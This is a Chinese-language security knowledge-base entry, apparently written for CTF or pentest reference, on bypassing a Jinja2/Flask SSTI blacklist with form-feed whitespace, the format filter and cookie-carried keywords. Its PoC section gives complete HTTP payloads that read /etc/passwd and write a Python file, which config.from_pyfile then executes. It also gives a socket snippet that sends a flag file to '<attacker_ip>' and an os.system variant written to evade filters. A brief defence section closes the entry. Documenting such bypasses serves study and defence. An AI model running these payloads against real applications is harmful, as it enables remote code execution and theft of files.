---
id: web-python-ssti-jinja2-formfeed-format-cookies-config-frompyfile-bypass
title: Jinja2 SSTI 黑名单绕过：%0c 换页符当空白并隔开 | 与过滤器名，Jinja2 format 过滤器的 %s 占位填 _ 拼出 __class__，request.cookies 传被禁词后 config.from_pyfile 执行载荷
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-formfeed-format-cookies-config-frompyfile-bypass
tags:
- python
- flask
- jinja2
- ssti
- waf-bypass
- blacklist
- format-string
- cookies
- config-from-pyfile
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1500
  verified_at: '2026-12-22T02:47:34+08:00'
  notes: 已对照原文核对：请求头 Server 为 Werkzeug/0.12.2 Python/2.7.12；request.args 黑名单 %20/%0a/__/[ ]/os/双引号/|[a-z]；%0c 作空白并隔开 | 与过滤器名（tab %09 备选）；Jinja format 过滤器 %s 占位配 a=_ 拼 __class__/__mro__/__subclasses__；request.cookies 传被禁词；写 /tmp/foo.py 后 config.from_pyfile 执行；读 /etc/passwd→.bash_history 找 flag 路径→读文件，均与原文一致。标题已将不准确的 str.format 表述修正为 Jinja2 format 过滤器并同步 staging。dedup 与 :c/%c 字符构造、hex attr 等卡区分成立，append_scenario 复核成立。
url: /docs/web/python/ssti/web-python-ssti-jinja2-formfeed-format-cookies-config-frompyfile-bypass/
draft: false
kb_aliases:
- Jinja2 %0c 换页符绕过
- Jinja2 SSTI 空格过滤绕过 换页符
- '|%0cattr 过滤器绕过'
- request.cookies 传 __class__
- format %s 拼下划线
- config.from_pyfile SSTI 加载载荷
---

## 一句话结论

Flask/Jinja2 存在 SSTI 且过滤器只扫描 query 参数中的空格、`%0a`、`__`、`[`、`]`、`os`、`"`、`|[a-z]` 等字面量时，可用换页符 `%0c` 当空白（同时让 `|` 后面不再是 a-z），用 `|%0cattr(...)` 取属性，用 `str.format` 的 `%s` 占位再由 `_` 填充拼出被禁的 `__class__`/`__mro__`/`__subclasses__`，把被禁词放到 `Cookie` 里经 `request.cookies` 读取（过滤器只看 query 参数），最后借 `config.from_pyfile` 执行写入的 Python 文件完成命令执行。

## 原理

- **过滤器覆盖面有限**：靶机只对 `request.args`（query 参数）做黑名单匹配，拦 `%20`（空格）、`%0a`（换行）、`__`、`[`、`]`、`os`、`"` 以及 `|` 后紧跟小写字母的组合；Cookie 头、以及模板渲染时才能确定的字符串都不在黑名单视野内。
- **`%0c` 是 Jinja2 承认的空白**：Jinja2 词法分析用 `\s+` 匹配空白，Python 正则的 `\s` 包含 `\x0c`（form feed）。于是 `{%set%0c...%}`、`|%0cattr(...)` 都能被正常解析，而 `|%0c` 避开了 `|[a-z]` 这条规则（`|` 后是控制字符不是字母）；写 `{%set%0ca,b,...=...%}` 时 `%0c` 就充当 `set` 后面的空格。
- **`format` 过滤器把 `%s` 填成 `_`**：Jinja2 的 `format` 过滤器做 Python `%` 格式化。把属性名写成 `%s%sclass%s%s` 的 query 参数值，并另带一个 `a=_`，模板里 `request.args.class|format(request.args.a,request.args.a,request.args.a,request.args.a)` 渲染出 `__class__`；再把结果交给 `attr` 过滤器作为属性名：`request|attr(<拼出的 __class__>)`。用同样方式拼 `__mro__`、`__subclasses__`、`__getitem__`、`read` 等，整个 payload 文本里不出现 `__`。
- **`request.cookies` 绕过**：既然过滤器只检查 query 参数，更直接的办法是把 `class=__class__`、`mro=__mro__`、`sub=__subclasses__`、`getitem=__getitem__`、`read=read` 放 Cookie 里，模板只写 `request.cookies.class` 等——payload 里没有任何被禁字面量。
- **属性链**：`request|attr(request.cookies.class)|attr(request.cookies.mro)|last()` 得到 `object`（或 `|attr(__subclasses__)()` 得到子类列表，`.pop(40)`/`|attr(getitem)(40)` 取到 `file` 类型），再以路径为参数实例化并 `read()` 读文件（`/etc/passwd` → 从 `.bash_history` 找到 flag 路径 → 读 flag）。
- **RCE 路径**：先取到 `file` 类型，以写模式打开 `/tmp/foo.py` 并写入 Python 代码：`(i|attr(subclasses))()).pop(40)(file,'w').write(payload)`；模板随后 `{{config.from_pyfile(request.args.file)}}`，Flask 的 `Config.from_pyfile` 会执行该文件从而执行代码（也可以用 `exec('import\x0co'+'s;o'+'s.system(...)')` 这种方式把 `os` 拆开避开 `os` 字面量）。
- **为什么成立**：黑名单是对请求文本做静态字符串匹配，而模板引擎在渲染阶段才把 `%0c` 当空白、把 `format` 的结果当属性名、把 Cookie 的值取出来——匹配文本与执行语义不一致。

## 触发条件

- 目标为 Flask/Jinja2 模板注入（如 `render_template_string` 拼接用户输入），且回显或存在布尔/报错通道。
- 过滤只针对 query 参数（或部分输入），对 Cookie/其他 header 不检查；被禁列表包含空格、`%0a`、`__`、`[`、`]`、`os`、`"` 等。
- Jinja2 未启用严格沙箱（可访问 `attr`、`format` 与 `__class__` 等特殊属性）。
- Jinja2 词法层把 `%0c` 当作空白（Python `\s` 包含 `\x0c`），且版本支持 `format`/`attr` 过滤器。
- 应用上下文里有 Flask `config`（`config.from_pyfile` 可用）或有写文件权限可落盘载荷。

## 利用步骤

1. 探测：提交 `secret={{2-1}}`，页面返回 `1 was not found.` 说明表达式被求值。
2. 判断过滤：试 `{{7*7}}`、空格、`__class__` 等确认哪些字面量被拦（本例为 `%20`、`%0a`、`__`、`[`、`]`、`os`、`"`、`|[a-z]`）。
3. 用 `%0c` 代替空白并隔开 `|` 与过滤器名：`{{request|%0cattr(request.cookies.class)}}`。
4. 把被禁词放 Cookie：`Cookie: class=__class__;mro=__mro__;sub=__subclasses__;getitem=__getitem__;read=read;file=/etc/passwd`，`secret` 里拼 `request.cookies.*` 的属性链读文件。
5. 或者把被禁词放 query 参数的 `%s` 占位串里（`class=%s%sclass%s%s&a=_`），用 `|format(request.args.a,...)` 渲染成 `__class__` 再 `|attr(...)`。
6. 读 `/etc/passwd` 找应用用户 → 读其 `.bash_history` 等找 flag 路径 → `file(path).read()` 读文件；或写 `/tmp/foo.py` 后 `{{config.from_pyfile(request.args.file)}}` 执行代码拿 shell。

## PoC

Cookie 传参读文件（payload 文本不含被禁字面量）：

```http
GET /?secret={{request|%0cattr(request.cookies.class)|%0cattr(request.cookies.mro)|%0clast()|%0cattr(request.cookies.sub)()|%0cattr(request.cookies.getitem)(40)(request.cookies.file)|%0cattr(request.cookies.read)()}} HTTP/1.1
Host: target
Cookie: class=__class__;mro=__mro__;sub=__subclasses__;getitem=__getitem__;read=read;file=/etc/passwd
```

`%s` + `format` 拼关键字并写文件、`config.from_pyfile` 执行：

```http
GET /?secret={%set%0ca,b,c,d,e,f,g,h,i=request|%0cattr(request.args.class|%0cformat(request.args.a,request.args.a,request.args.a,request.args.a))|%0cattr(request.args.mro|%0cformat(request.args.a,request.args.a,request.args.a,request.args.a))%}{{(i|%0cattr(request.args.subc|%0cformat(request.args.a,request.args.a,request.args.a,request.args.a))()).pop(40)(request.args.file,request.args.write).write(request.args.payload)}}{{config.from_pyfile(request.args.file)}}&class=%s%sclass%s%s&mro=%s%smro%s%s&subc=%s%ssubclasses%s%s&a=_&file=/tmp/foo.py&write=w&payload=<URL 编码后的 Python 代码> HTTP/1.1
Host: target
```

`payload` 例如（URL 编码后提交，连接后把 flag 内容发回监听端）：

```python
import socket
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('<attacker_ip>',2333));s.send(open('/path/to/flag').read())
```

不使用 `os` 字面量的执行变体（`%0c` 作空白、字符串拼接拆开 `os`）：

```python
a='import\x0co'+'s;o'+'s.system(\'ls /path\')';exec(a)
```

## 变体与关联

- **同族绕过**：十六进制下划线 + attr + request.args 拆分见 `web-python-ssti-jinja2-waf-bypass-hex-attr-args`；`{0:c}`/`%c` 字符构造见 `web-python-ssti-jinja2-format-c-spec-char-construction-bypass`、`web-python-ssti-jinja2-percent-c-char-blacklist-bypass`；request 访问器被禁时借请求头取词见 `web-python-ssti-jinja2-request-header-selected-accessor-json-identifier-smuggle`。
- **其它可换的空白字符**：`%09`（tab）同样能代替空格；`|%0c` 的本质是让正则 `|[a-z]` 失配，除 `%0c` 外也可用注释或其它空白变体。
- **取词来源**：Cookie 只是其中一种；任何不过滤的输入面（Header、POST 体、路径）都能用于 `request.*` 取被禁词。
- **RCE 收尾**：除 `config.from_pyfile` 执行写入的文件外，也可在子类里找 `os._wrap_close` 等直接 `popen`；沙箱开启时这些链会失效。

## 检测与防御

- **代码侧**：不要把用户输入当模板渲染（用 `render_template` + 转义）；必须动态渲染时使用 `SandboxedEnvironment` 并限制危险属性/过滤器；禁用或限制 `config` 等全局对象。
- **过滤/检测**：对模板表达式做语义化检测而非仅黑名单；拦截 `class`、`mro`、`subclasses`、`getitem`、`attr`、`format`、`from_pyfile` 等组合；对 Cookie/Header 与 query 一并检查；注意控制字符 `%0c`/`%09`。
- **运行时**：关闭调试、最小权限运行，禁止 Web 进程写可执行文件到可加载路径；监控异常子进程与出网连接。
- **响应**：出现 SSTI 迹象（`{{`、`{%` 被求值）时立即出网封禁、清理记忆文件、轮换密钥。
